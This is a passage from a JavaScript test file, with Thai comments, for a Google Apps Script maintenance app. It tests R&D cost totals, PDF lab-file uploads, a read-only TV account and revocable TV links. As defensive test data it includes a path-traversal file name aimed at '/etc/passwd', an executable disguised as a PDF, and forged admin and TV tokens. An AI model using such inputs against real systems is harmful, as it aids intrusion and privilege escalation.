    [{ "รหัสโปรเจค": "P", "รหัสงาน": "P.01", "หมวด": "วัตถุดิบ", "จำนวนเงิน": 0.1, "สถานะ": "ปกติ" }, { "รหัสโปรเจค": "P", "รหัสงาน": "P.01", "หมวด": "วัตถุดิบ", "จำนวนเงิน": 0.2, "สถานะ": "ปกติ" },
     { "รหัสโปรเจค": "P", "รหัสงาน": "", "หมวด": "อื่น ๆ", "จำนวนเงิน": "1,000", "สถานะ": "ปกติ" }, { "รหัสโปรเจค": "P", "รหัสงาน": "P.02", "หมวด": "วัตถุดิบ", "จำนวนเงิน": 999, "สถานะ": "ยกเลิก" }],
    [{ "รหัสโปรเจค": "P", "ค่าใช้จ่าย": 3500, "สถานะ": "ส่งแล้ว" }, { "รหัสโปรเจค": "P", "ค่าใช้จ่าย": 500, "สถานะ": "ยกเลิก" }, { "รหัสโปรเจค": "", "ค่าใช้จ่าย": 777, "สถานะ": "ส่งแล้ว" }]));
  assert.deepStrictEqual(sum.P, { ledger: 30, lab: 350000, byCat: { "วัตถุดิบ": 30, "อื่น ๆ": 0 }, byTask: { "P.01": 30 } }, "0.1+0.2 = 30 สตางค์พอดี · ยกเลิกไม่นับ · ค่าที่อ่านไม่ได้นับ 0 · Lab ที่ยกเลิก/ไม่ผูกโปรเจคไม่นับ");
  assert.ok(app.includes("function rdExpHtml()") && app.includes('data-rdsub="exp"') === false && fs.readFileSync("gas/index.html", "utf8").includes('data-rdsub="exp"'));
  assert.ok(app.includes("apiRdSaveExp") && app.includes('data-rdexpp'));
}

// ═══ R&D: แนบ PDF ผล Lab (เก็บใน Drive) ═══
{
  const nodeCrypto = require("crypto");
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD, [g.SHEET_RDFILE]: g.RDFILE_HEAD };
  const fk = {}, audits = [];
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" };
  g.requireAuth_ = () => Object.assign({}, user);
  g.partSheet_ = () => ""; g.sheet_ = (n) => fake(n); g.partsRead_ = (n) => objs(n);
  g.writeAudit_ = (a, id, d) => audits.push({ a, id, d: JSON.parse(JSON.stringify(d || [])) });
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; g.SpreadsheetApp = { flush() {} };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  g.rdToday_ = () => "2026-10-19"; g.Logger = { log() {} };
  g.usersNow_ = () => ({ "r@x": { name: "หัวหน้า", role: "TECH", perms: "RD", active: true } });
  // Google services จำลอง
  const signed = (buf) => Array.from(buf, (b) => (b > 127 ? b - 256 : b));
  g.Utilities = {
    DigestAlgorithm: { SHA_256: "sha256" },
    base64Decode: (s) => { if (/[^A-Za-z0-9+\/=]/.test(s)) throw new Error("bad base64"); return signed(Buffer.from(s, "base64")); },
    base64Encode: (bytes) => Buffer.from(bytes.map((b) => b & 255)).toString("base64"),
    computeDigest: (alg, bytes) => signed(nodeCrypto.createHash("sha256").update(Buffer.from(bytes.map((b) => b & 255))).digest()),
    newBlob: (bytes, mime, name) => ({ getBytes: () => bytes, mime, name }),
    formatDate: (d) => d.toISOString().slice(0, 10)
  };
  const store = {}, props = {}, created = [];
  const folder = { getId: () => "FOLDER1", isTrashed: () => false, createFile: (blob) => { const id = "FILE" + (created.length + 1); store[id] = blob; created.push(blob.name); return { getId: () => id }; } };
  g.DriveApp = { getFolderById: (id) => { if (id !== "FOLDER1") throw new Error("no folder"); return folder; }, createFolder: () => folder, getFileById: (id) => { if (!store[id]) throw new Error("no file"); return { getBlob: () => ({ getBytes: () => store[id].getBytes() }) }; } };
  g.PropertiesService = { getScriptProperties: () => ({ getProperty: (k) => props[k] || null, setProperty: (k, v) => { props[k] = v; } }) };
  const J = (o) => JSON.parse(JSON.stringify(o));
  const pdf = (extra) => Buffer.concat([Buffer.from("%PDF-1.4\n"), Buffer.from(extra || "สมมติ ผลทดสอบ"), Buffer.from("\n%%EOF")]);
  const U = (o) => J(g.apiRdUploadFile("t", o));

  const lab = J(g.apiRdSaveLab("t", { tests: "ทดสอบ", lab: "Lab", kind: "ภายนอก" }))["รหัสตัวอย่าง"];
  const ok = { lab, name: "C:\\fakepath\\ผลทดสอบ Lab A.pdf", b64: pdf("A").toString("base64") };

  // แนบสำเร็จ: ชื่อถูกล้างพาธ · เก็บแฮช · ไม่เปิดเผยรหัสไฟล์ใน Drive · ลง Audit
  const a = U(ok);
  assert.strictEqual(a["รหัสไฟล์"], "RD-F-2610-001");
  assert.strictEqual(a["ชื่อไฟล์"], "ผลทดสอบ Lab A.pdf", "ตัดพาธฝั่งเครื่องผู้ใช้ทิ้ง");
  assert.strictEqual(a["SHA-256"], nodeCrypto.createHash("sha256").update(pdf("A")).digest("hex"));
  assert.ok(!("Drive ไฟล์" in a), "ผลที่ตอบกลับต้องไม่มีรหัสไฟล์ใน Drive");
  assert.deepStrictEqual(created, [lab + "_ผลทดสอบ Lab A.pdf"], "ชื่อใน Drive นำหน้าด้วยรหัสตัวอย่าง");
  assert.strictEqual(props.RD_LAB_FOLDER, "FOLDER1", "รหัสโฟลเดอร์อยู่ใน Script Properties");
  assert.ok(audits.some((x) => x.a.indexOf("ไฟล์ผล Lab") >= 0));
  assert.ok(!JSON.stringify(g.apiRdBoard("t").files).includes("FILE1"), "กระดานไม่ส่งรหัสไฟล์ใน Drive ออกหน้าเว็บ");

  // ตรวจไฟล์: ต้องเป็น PDF จริง (ดูไบต์ ไม่เชื่อนามสกุล) · ขนาด · ซ้ำ · ตัวอย่างต้องมีจริง
  const n0 = created.length, rows0 = fk[g.SHEET_RDFILE].rows.length;
  assert.throws(() => U({ lab, name: "x.pdf", b64: Buffer.from("MZ\x90\x00 exe ปลอมเป็น pdf").toString("base64") }), /ไม่ใช่ PDF/);
  assert.throws(() => U({ lab, name: "x.exe", b64: pdf().toString("base64") }), /นามสกุล \.pdf/);
  assert.throws(() => U({ lab, name: "x.pdf", b64: "***ไม่ใช่ base64***" }), /เสียหาย/);
  assert.throws(() => U({ lab, name: "x.pdf", b64: "" }), /ไม่พบข้อมูลไฟล์/);
  assert.throws(() => U({ lab, name: "x.pdf", b64: pdf("ก".repeat(9 * 1024 * 1024)).toString("base64") }), /ใหญ่เกิน 8 MB/);
  assert.throws(() => U(ok), /แนบ.*ไว้แล้ว/, "ไฟล์เดียวกัน (แฮชเดิม) แนบซ้ำกับตัวอย่างเดิมไม่ได้");
  assert.throws(() => U({ lab: "RD-9999-999", name: "x.pdf", b64: pdf().toString("base64") }), /ไม่พบตัวอย่าง/);
  assert.strictEqual(created.length, n0, "ที่ถูกปฏิเสธต้องไม่สร้างไฟล์ใน Drive");
  assert.strictEqual(fk[g.SHEET_RDFILE].rows.length, rows0, "ที่ถูกปฏิเสธต้องไม่เขียนทะเบียน");
  // ไฟล์เดียวกันแนบกับอีกตัวอย่างได้
  const lab2 = J(g.apiRdSaveLab("t", { tests: "ทดสอบ 2", lab: "Lab", kind: "ภายนอก" }))["รหัสตัวอย่าง"];
  assert.strictEqual(U({ lab: lab2, name: "same.pdf", b64: pdf("A").toString("base64") })["รหัสไฟล์"], "RD-F-2610-002");

  // ดาวน์โหลด: ได้ไบต์เดิมครบ · ลง RD-Log · ผู้ดูอย่างเดียวเปิดได้ · ไม่มีสิทธิ์เปิดไม่ได้
  const got = J(g.apiRdGetFile("t", a["รหัสไฟล์"]));
  assert.strictEqual(got.name, "ผลทดสอบ Lab A.pdf");
  assert.ok(Buffer.from(got.b64, "base64").equals(pdf("A")), "ไบต์ที่ได้ต้องตรงกับที่แนบ");
  assert.ok(objs(g.SHEET_RDLOG).some((x) => x["การกระทำ"] === "เปิดไฟล์" && x["เป้าหมาย"] === a["รหัสไฟล์"]), "การเปิดไฟล์ทุกครั้งมีรอย");
  assert.throws(() => g.apiRdGetFile("t", "RD-F-0000-000"), /ไม่พบไฟล์/);
  user = { name: "ผู้บริหาร", email: "b@x", role: "ENG", perms: "RDVIEW" };
  assert.ok(g.apiRdGetFile("t", a["รหัสไฟล์"]).b64.length > 10, "RDVIEW เปิดดูผลได้");
  assert.throws(() => U({ lab, name: "y.pdf", b64: pdf("B").toString("base64") }), /ดูข้อมูล R&D ได้อย่างเดียว/, "RDVIEW แนบไม่ได้");
  assert.throws(() => g.apiRdVoidFile("t", a["รหัสไฟล์"], "x"), /ดูข้อมูล R&D ได้อย่างเดียว/);
  user = { name: "ช่าง", email: "t@x", role: "TECH", perms: "" };
  assert.throws(() => g.apiRdGetFile("t", a["รหัสไฟล์"]), /ไม่มีสิทธิ์/); assert.throws(() => U(ok), /ไม่มีสิทธิ์/);

  // ยกเลิก: ต้องมีเหตุผล · ครั้งเดียว · ไฟล์ใน Drive ยังอยู่ (หลักฐาน) · ยกเลิกแล้วแนบไฟล์เดิมซ้ำได้
  user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" };
  assert.throws(() => g.apiRdVoidFile("t", a["รหัสไฟล์"], "  "), /ต้องระบุ/);
  const v = J(g.apiRdVoidFile("t", a["รหัสไฟล์"], "แนบผิดตัวอย่าง"));
  assert.deepStrictEqual([v["สถานะ"], v["เหตุผลยกเลิก"]], ["ยกเลิก", "แนบผิดตัวอย่าง"]);
  assert.throws(() => g.apiRdVoidFile("t", a["รหัสไฟล์"], "อีกที"), /ยกเลิกไปแล้ว/);
  assert.ok(store.FILE1, "ไฟล์ใน Drive ไม่ถูกลบ");
  assert.ok(g.apiRdGetFile("t", a["รหัสไฟล์"]).b64, "ไฟล์ที่ยกเลิกแล้วยังเปิดดูได้ (หลักฐาน)");
  assert.strictEqual(U(ok)["รหัสไฟล์"], "RD-F-2610-003", "ยกเลิกแล้วแนบไฟล์เดิมใหม่ได้");

  // ชื่อไฟล์
  assert.strictEqual(g.rdFileName_("../../etc/pass<wd>.PDF"), "passwd.PDF");
  assert.strictEqual(g.rdFileName_("a".repeat(150) + ".pdf").length <= 100, true);
  assert.throws(() => g.rdFileName_(".pdf"), /ไม่ถูกต้อง/);

  // หน้าเว็บ
  const app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(app.includes("apiRdUploadFile") && app.includes("apiRdGetFile") && app.includes("apiRdVoidFile") && app.includes("data-rdattach") && app.includes("data-rdfile"));
  assert.ok(!/\bprompt\(/.test(app.slice(app.indexOf("function rdVoidFile"), app.indexOf("function rdVoidFile") + 600)), "GAS iframe บล็อก prompt/confirm — ใช้ช่องกรอกเหตุผลในหน้าแทน");
  for (const f of ["apiRdUploadFile", "apiRdVoidFile", "apiRdGetFile"]) assert.ok(new RegExp("function " + f + "\\(token[^)]*\\) \\{\\s*var u = requireRd_\\(token").test(fs.readFileSync("gas/Code.gs", "utf8")), f + " ต้องตรวจสิทธิ์เป็นบรรทัดแรก");
}

// ═══ บัญชี TV (จอทีวีโรงงาน): ดูได้ทุกหน้าที่เปิดให้ แต่เขียนอะไรไม่ได้เลย — บังคับที่ server ═══
{
  const nodeCrypto = require("crypto");
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);

  // ── ตารางสิทธิ์ของ requireAuth_ ──
  const tv = { email: "tv@x", name: "จอทีวี", role: "TV" };
  let live = { "tv@x": { name: "จอทีวี", role: "TV", active: true, perms: "" } };
  g.userFromToken_ = (t) => (t === "tv" ? Object.assign({}, tv) : t === "tech" ? { email: "t@x", name: "ช่าง", role: "TECH" } : null);
  g.usersNow_ = () => live;
  live["t@x"] = { name: "ช่าง", role: "TECH", active: true, perms: "" };
  assert.throws(() => g.requireAuth_("tv"), /ดูข้อมูลได้อย่างเดียว/, "ไม่ได้ประกาศว่าอ่านอย่างเดียว = TV เรียกไม่ได้ (ปฏิเสธเป็นค่าเริ่มต้น)");
  assert.throws(() => g.requireAuth_("tv", "LEAD"), /ดูข้อมูลได้อย่างเดียว/);
  assert.strictEqual(g.requireAuth_("tv", undefined, true).role, "TV");
  assert.strictEqual(g.requireAuth_("tv", "LEAD", true).role, "TV", "TV ดูหน้าที่หัวหน้างานดูได้");
  assert.throws(() => g.requireAuth_("tv", "ADMIN", true), /ไม่มีสิทธิ์/, "งานผู้ดูแลระบบไม่เปิดให้ TV");
  assert.strictEqual(g.requireAuth_("tech").role, "TECH", "บทบาทอื่นเหมือนเดิม");
  assert.throws(() => g.requireAuth_("tech", "LEAD", true), /ไม่มีสิทธิ์/, "ธง readOnlyOk ไม่ลดเกณฑ์ของบทบาทอื่น");
  live["tv@x"].role = "TECH";
  assert.strictEqual(g.requireAuth_("tv").role, "TECH", "บทบาทอ่านสดจากชีต: ถูกเปลี่ยนจาก TV เป็นช่าง = เป็นช่างทันที");
  live["tv@x"].role = "TV"; live["tv@x"].active = false;
  assert.throws(() => g.requireAuth_("tv", undefined, true), /ถูกปิดใช้งาน/, "ปิดบัญชี TV แล้วตัดทันที");
  live["tv@x"].active = true;

  // ── ทุก api ที่รับ token: ที่ไม่ได้อยู่ในรายการ "อ่านอย่างเดียว" ต้องปฏิเสธ TV (ปักรายการไว้ ให้เพิ่มทีละตัวโดยตั้งใจ) ──
  const READ = ["apiCheckDetail", "apiCheckScore", "apiCheckToken", "apiGetDailyCheck", "apiGetPMPlan", "apiGetTickets", "apiIsoAccess", "apiIsoOverview", "apiKpiNotes", "apiMachineLog", "apiMachineUptime", "apiManuals",
    "apiParamData", "apiParamMachine", "apiParamStatus", "apiPartDiagram", "apiPartDiagrams", "apiPartPhoto", "apiPmCalendar", "apiPmMaster", "apiRdAccess", "apiRdAlerts", "apiRdBoard", "apiRdGetFile",
    "apiTicketMoves", "apiTicketNotes", "apiTimeline", "apiTvTickets"].sort();
  const all = [...code.matchAll(/^function (api\w+)\(([^)]*)\)/gm)].map((m) => ({ name: m[1], params: m[2] }));
  const withToken = all.filter((f) => /^token\b/.test(f.params)).map((f) => f.name);
  const declaredRead = withToken.filter((n) => {
    const i = code.indexOf("function " + n + "("), j = code.indexOf("\nfunction ", i + 10), body = code.slice(i, j > 0 ? j : code.length);
    return /requireAuth_\(token[^)]*, true\)/.test(body) || /requireRd_\(token, false\)/.test(body) || /verify_\(token\)/.test(body);
  }).sort();
  assert.deepStrictEqual(declaredRead, READ, "รายการ api ที่ TV เรียกได้เปลี่ยนไป — ตรวจว่าเป็น 'อ่านอย่างเดียว' จริงแล้วค่อยแก้รายการนี้");
  const writes = withToken.filter((n) => READ.indexOf(n) < 0 && n !== "apiLogin" && n !== "apiGetConfig");   // apiGetConfig อ่านอย่างเดียวและไม่เขียนอะไร (แค่เลือกว่าส่งค่าตั้งแบบเต็มหรือแบบสาธารณะ)
  assert.ok(writes.length > 25, "ต้องมี api เขียนให้ตรวจ (" + writes.length + ")");
  // เรียกจริงด้วย TV: ต้องถูกปฏิเสธก่อนแตะชีตใดๆ
  g.sheet_ = () => { throw new Error("ห้ามแตะชีต"); }; g.partSheet_ = () => { throw new Error("ห้ามแตะชีต"); };
  g.LockService = { getScriptLock: () => { throw new Error("ห้ามล็อก"); } };
  writes.forEach((n) => assert.throws(() => g[n]("tv", "x", "y", "z"), /บัญชี TV ดูข้อมูลได้อย่างเดียว|บัญชี TV ไม่มีสิทธิ์|ไม่มีสิทธิ์ใช้งาน R&D|ดูข้อมูล R&D ได้อย่างเดียว/, n + " ต้องปฏิเสธบัญชี TV"));
  // R&D: TV มีสิทธิ์เสริม RD ก็แก้ไม่ได้ (ดูได้เท่านั้น)
  ["RD", "RDVIEW", ""].forEach((p) => assert.strictEqual(g.rdLevel_({ role: "TV", perms: p }), "tv", "TV เห็น R&D ชุดย่อยเสมอ แก้ไม่ได้ (สิทธิ์เสริม: " + p + ")"));
  assert.strictEqual(g.rdLevel_({ role: "TECH", perms: "RD" }), "edit", "บทบาทอื่นเหมือนเดิม");
  live["tv@x"].perms = "RD";
  assert.throws(() => g.apiRdSaveProject("tv", { name: "x", type: "สินค้าใหม่", owner: "a" }), /TV ดูข้อมูลได้อย่างเดียว/);

  // ── token: TV อายุ 30 วัน บทบาทอื่น 8 ชม. · apiLogin ใช้ค่าเหล่านี้ทั้งสองทาง · verify_ ตัดบัญชีที่ปิดแล้ว ──
  g.Utilities = {
    Charset: { UTF_8: "utf8" },
    computeHmacSha256Signature: (m, k) => Array.from(nodeCrypto.createHmac("sha256", k).update(String(m)).digest(), (b) => (b > 127 ? b - 256 : b)),
    base64EncodeWebSafe: (str) => Buffer.from(str, "utf8").toString("base64").replace(/\+/g, "-").replace(/\//g, "_"),
    base64DecodeWebSafe: (b) => Array.from(Buffer.from(b.replace(/-/g, "+").replace(/_/g, "/"), "base64")),
    newBlob: (bytes) => ({ getDataAsString: () => Buffer.from(bytes).toString("utf8") })
  };
  g.prop_ = () => "secret";
  const g2 = {}; vm.runInNewContext(code, g2);
  g2.Utilities = g.Utilities; g2.prop_ = g.prop_;
  let live2 = { "tv@x": { name: "จอทีวี", role: "TV", active: true, perms: "" } };
  g2.usersNow_ = () => live2;
  const ttl = (tok) => JSON.parse(Buffer.from(tok.split(".")[0].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8")).x - Date.now();
  const tvTok = g2.signUser_({ email: "tv@x", name: "จอทีวี", role: "TV" }, g2.TV_TTL_SEC), techTok = g2.signUser_({ email: "tv@x", name: "x", role: "TECH" }, 0);
  assert.ok(Math.abs(ttl(tvTok) - 30 * 86400e3) < 5000, "token ของ TV อายุ 30 วัน");
  assert.ok(Math.abs(ttl(techTok) - 8 * 3600e3) < 5000, "token ช่างอายุ 8 ชม. เหมือนเดิม");
  assert.strictEqual(g2.verify_(tvTok), true);
  live2["tv@x"].active = false; assert.strictEqual(g2.verify_(tvTok), false, "ปิดบัญชีแล้ว token อายุยาวต้องไม่เห็นข้อมูลเต็มอีก");
  delete live2["tv@x"]; assert.strictEqual(g2.verify_(tvTok), false, "ลบบัญชีแล้วต้องไม่ผ่าน");
  assert.strictEqual(g2.apiCheckToken(tvTok).valid, false);
  g2.usersNow_ = () => null; assert.strictEqual(g2.verify_(tvTok), true, "อ่านชีตไม่ได้ = ไม่ล็อกทั้งโรงงานออก");
  const loginSrc = code.slice(code.indexOf("function apiLogin("), code.indexOf("function resetPin("));
  assert.strictEqual((loginSrc.match(/return loginOut_\(user, keep, /g) || []).length, 2, "ทั้งทางตั้ง PIN ครั้งแรกและทางล็อกอินปกติใช้ตัวช่วยเดียวกัน (อายุ token ตัดสินที่เดียว)");
  assert.ok(/user\.role === 'TV' \? TV_TTL_SEC/.test(code.slice(code.indexOf("function loginOut_("), code.indexOf("function apiLogin("))), "TV ยังได้ 30 วันในตัวช่วย");
}

// ═══ ลิงก์ทีวีแบบอ่านอย่างเดียว (?tv=1&k=…): สร้าง · แลก token · หมดอายุ · เพิกถอน · ปลอม ═══
{
  const nodeCrypto = require("crypto");
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const sig = (buf) => Array.from(buf, (b) => (b > 127 ? b - 256 : b));
  g.Utilities = {
    DigestAlgorithm: { SHA_256: "sha256" }, Charset: { UTF_8: "utf8" },
    computeDigest: (a, str) => sig(nodeCrypto.createHash("sha256").update(String(str)).digest()),
    computeHmacSha256Signature: (m, k) => sig(nodeCrypto.createHmac("sha256", k).update(String(m)).digest()),
    getUuid: () => nodeCrypto.randomUUID(), sleep() {},
    base64EncodeWebSafe: (str) => Buffer.from(str, "utf8").toString("base64").replace(/\+/g, "-").replace(/\//g, "_"),
    base64DecodeWebSafe: (b) => Array.from(Buffer.from(b.replace(/-/g, "+").replace(/_/g, "/"), "base64")),
    newBlob: (bytes) => ({ getDataAsString: () => Buffer.from(bytes).toString("utf8") }),
    formatDate: (d, tz, f) => d.toLocaleString("sv-SE", { timeZone: tz }).slice(0, 10)
  };
  g.prop_ = () => "secret"; g.Logger = { log() {} }; g.writeAudit_ = () => {}; g.SpreadsheetApp = { flush() {} };
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {} }) };
  g.ScriptApp = { getService: () => ({ getUrl: () => "https://x/exec" }) };
  const rows = [];
  const H = g.TVLINK_HEAD;
  g.partSheet_ = () => ""; g.partsRead_ = () => rows.map((r) => Object.fromEntries(head.map((h, i) => [h, r[i]])));
  let head = H.slice();
  g.sheet_ = () => ({ getLastRow: () => rows.length + 1, getLastColumn: () => head.length,
    getRange: (r, c, nr, nc) => ({ setNumberFormat() {}, setValues: (v) => { v.forEach((x, i) => { rows[r - 2 + i] = x.slice(); }); }, setValue: (v) => { rows[r - 2][c - 1] = v; },
      getValues: () => (r === 1 ? [head.slice(c - 1, c - 1 + nc)] : rows.slice(r - 2, r - 2 + nr).map((x) => x.slice(c - 1, c - 1 + nc))) }) });
  const refOf = (i) => g.tvRefOf_({ "รหัส": rows[i][0], "แฮชคีย์ (SHA-256)": rows[i][2] });
  const who = (a) => ({ getActiveUser: () => ({ getEmail: () => a }), getEffectiveUser: () => ({ getEmail: () => "owner@x" }) });
  g.usersNow_ = () => ({});

  // สร้าง/เพิกถอนทำได้เฉพาะเจ้าของจาก editor
  g.Session = who("");        assert.throws(() => g.createTvLink("จอ", 30), /เฉพาะเจ้าของสคริปต์/); assert.throws(() => g.revokeTvLink("L-001"), /เฉพาะเจ้าของสคริปต์/);
  g.Session = who("a@x");     assert.throws(() => g.createTvLink("จอ", 30), /เฉพาะเจ้าของสคริปต์/);
  assert.strictEqual(rows.length, 0, "ถูกปฏิเสธแล้วต้องไม่เขียนชีต");
  g.Session = who("owner@x");
  assert.throws(() => g.createTvLink("", 30), /ใส่ชื่อจอ/); assert.throws(() => g.createTvLink("จอ", 0), /1–365/); assert.throws(() => g.createTvLink("จอ", 400), /1–365/); assert.throws(() => g.createTvLink("จอ", "abc"), /1–365/);
  const url = g.createTvLink("จอโรงงานชั้น 1", 30);
  const m = /^https:\/\/x\/exec\?tv=1&k=(tv[0-9a-f]{32})$/.exec(url);
  assert.ok(m, "รูปแบบลิงก์ " + url);
  const key = m[1];
  assert.strictEqual(rows.length, 1);
  assert.strictEqual(rows[0][0], "L-001"); assert.strictEqual(rows[0][2], nodeCrypto.createHash("sha256").update(key).digest("hex"), "เก็บแฮช");
  assert.ok(!JSON.stringify(rows).includes(key), "ชีตต้องไม่มีคีย์ตัวจริง");
  assert.ok(rows[0][4] > new Date().toISOString().slice(0, 10), "วันหมดอายุอยู่ในอนาคต");
  const url2 = g.createTvLink("จอ 2");
  assert.strictEqual(rows[1][0], "L-002"); assert.notStrictEqual(url2.split("k=")[1], key, "คีย์ไม่ซ้ำ");

  // แลก token
  const ttl = (tok) => JSON.parse(Buffer.from(tok.split(".")[0].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8")).x - Date.now();
  const r = g.apiTvLogin(key);
  assert.strictEqual(r.user.role, "TV"); assert.match(r.user.email, /^tv-link:L-001:[0-9a-f]{8}$/, "ตัวตนผูกแฮชของคีย์"); assert.match(r.user.name, /จอโรงงานชั้น 1/);
  assert.ok(Math.abs(ttl(r.token) - 6 * 3600e3) < 5000, "session token อายุ 6 ชม.");
  ["", "x", "tv" + "0".repeat(32), "tv" + "g".repeat(32), key.toUpperCase(), key + "0", undefined, null, {}].forEach((k) => assert.throws(() => g.apiTvLogin(k), /ลิงก์ TV ไม่ถูกต้อง/, "คีย์ผิดรูป/ไม่รู้จัก: " + String(k)));

  // สิทธิ์: อ่านได้ เขียนไม่ได้ · R&D/ผู้ดูแลระบบไม่ได้
  assert.strictEqual(g.requireAuth_(r.token, undefined, true).role, "TV");
  assert.strictEqual(g.requireAuth_(r.token, "LEAD", true).role, "TV");
  assert.throws(() => g.requireAuth_(r.token), /ดูข้อมูลได้อย่างเดียว/);
  assert.throws(() => g.requireAuth_(r.token, "ADMIN", true), /ไม่มีสิทธิ์/);
  assert.strictEqual(g.apiRdAccess(r.token).level, "tv", "ลิงก์ทีวีเห็น R&D ชุดย่อย (โปรเจค · ส่ง Lab · มาตรฐาน)");
  assert.strictEqual(g.verify_(r.token), true); assert.strictEqual(g.apiCheckToken(r.token).valid, true);

  // token ปลอม/อ้างบทบาทอื่น: ตัวตน tv-link เป็น TV เสมอ · ลิงก์ที่ไม่มีจริงใช้ไม่ได้
  const forgedAdmin = g.signUser_({ email: "tv-link:" + refOf(0), name: "x", role: "ADMIN" }, 3600);
  assert.throws(() => g.requireAuth_(forgedAdmin), /ดูข้อมูลได้อย่างเดียว/, "อ้างเป็น ADMIN ก็ยังเป็น TV");
  assert.throws(() => g.requireAuth_(forgedAdmin, "ADMIN", true), /ไม่มีสิทธิ์/);
  const ghost = g.signUser_({ email: "tv-link:L-999:00000000", name: "x", role: "TV" }, 3600);
  assert.throws(() => g.requireAuth_(ghost, undefined, true), /เพิกถอนหรือหมดอายุ/); assert.strictEqual(g.verify_(ghost), false);
  assert.throws(() => g.requireAuth_(r.token.slice(0, -2) + (r.token.endsWith("00") ? "11" : "00"), undefined, true), /เข้าสู่ระบบ/, "ลายเซ็นผิด");

  // หมดอายุ (ข้อความ/Date/อ่านไม่ออก)
  rows[1][4] = "2020-01-01"; assert.strictEqual(g.tvLinkLive_(refOf(1)), null);
  rows[1][4] = new Date(Date.now() - 864e5); assert.strictEqual(g.tvLinkLive_(refOf(1)), null, "Date ในอดีต");
  rows[1][4] = new Date(Date.now() + 864e5); assert.ok(g.tvLinkLive_(refOf(1)), "Date ในอนาคต");
  ["ไม่ใช่วันที่", "2569-12-31", "9999-12-31", "2026-12", "", null].forEach((v) => { rows[1][4] = v; assert.strictEqual(g.tvLinkLive_(refOf(1)), null, "ใช้ไม่ได้: " + String(v)); });
  rows[1][4] = new Date(Date.now() + 500 * 864e5); assert.strictEqual(g.tvLinkLive_(refOf(1)), null, "ไกลเกิน 400 วัน (พิมพ์ผิดปี) = ไม่ถือว่าใช้ได้");
  rows[1][4] = new Date(Date.now() + 30 * 864e5);
  const saved = rows[0][4]; rows[0][4] = "2020-01-01";
  assert.throws(() => g.apiTvLogin(key), /ลิงก์ TV ไม่ถูกต้อง/); assert.throws(() => g.requireAuth_(r.token, undefined, true), /เพิกถอนหรือหมดอายุ/); assert.strictEqual(g.verify_(r.token), false);
  rows[0][4] = saved; assert.strictEqual(g.verify_(r.token), true, "ต่ออายุในชีตแล้วใช้ได้อีก");

  // เพิกถอน: มีผลทันทีทั้งคีย์และ token ที่ค้าง · อีกจอไม่กระทบ
  assert.throws(() => g.revokeTvLink("L-404"), /ไม่พบลิงก์/);
  assert.match(g.revokeTvLink("L-001"), /เพิกถอน L-001 แล้ว/);
  assert.throws(() => g.apiTvLogin(key), /ลิงก์ TV ไม่ถูกต้อง/); assert.throws(() => g.requireAuth_(r.token, undefined, true), /เพิกถอนหรือหมดอายุ/);
  assert.strictEqual(g.verify_(r.token), false); assert.strictEqual(g.apiCheckToken(r.token).valid, false);
  assert.ok(g.apiTvLogin(url2.split("k=")[1]).token, "จอ 2 ยังใช้ได้");

  // รหัสซ้ำ (ก๊อปแถว) · รหัสถูกใช้ซ้ำหลังลบแถว · เพิกถอนรหัสซ้ำ · คอลัมน์ถูกสลับ
  const tok2 = g.apiTvLogin(url2.split("k=")[1]).token;
  rows.push(rows[1].slice());                                        // ก๊อปแถวของจอ 2 → รหัสซ้ำ 2 แถว
  assert.strictEqual(g.tvLinkLive_(refOf(1)), null, "รหัสซ้ำ = ปฏิเสธ ไม่เดา");
  assert.throws(() => g.requireAuth_(tok2, undefined, true), /เพิกถอนหรือหมดอายุ/); assert.throws(() => g.apiTvLogin(url2.split("k=")[1]), /ลิงก์ TV ไม่ถูกต้อง/, "แฮชซ้ำหลายแถว = ปฏิเสธ");
  rows.pop();
  assert.ok(g.tvLinkLive_(refOf(1)), "ลบแถวซ้ำแล้วกลับมาใช้ได้");
  rows[1][2] = nodeCrypto.createHash("sha256").update("tv" + "b".repeat(32)).digest("hex");   // แถวถูกแทนด้วยคีย์ใหม่ รหัสเดิม
  assert.throws(() => g.requireAuth_(tok2, undefined, true), /เพิกถอนหรือหมดอายุ/, "token เก่าของคีย์เดิมใช้กับแถวที่เปลี่ยนคีย์แล้วไม่ได้");
  rows[1][2] = nodeCrypto.createHash("sha256").update(url2.split("k=")[1]).digest("hex");
  assert.ok(g.requireAuth_(tok2, undefined, true));
  rows.push(rows[1].slice()); assert.match(g.revokeTvLink("L-002"), /พบรหัสซ้ำ 2 แถว/); rows.pop();
  assert.strictEqual(g.tvLinkLive_(refOf(1)), null, "เพิกถอนครบทุกแถวที่รหัสตรง");
  rows[1][5] = "";
  const swap = (x, y) => { [head[x], head[y]] = [head[y], head[x]]; rows.forEach((r) => { [r[x], r[y]] = [r[y], r[x]]; }); };
  swap(5, 6);                                                         // มีคนสลับคอลัมน์ เพิกถอน ↔ ใช้ล่าสุด (หัวและข้อมูลสลับไปด้วยกัน)
  g.revokeTvLink("L-002");                                            // ต้องหาคอลัมน์จากหัวจริง ไม่ใช่เลขตายตัวที่ 6
  const after = g.partsRead_()[1];
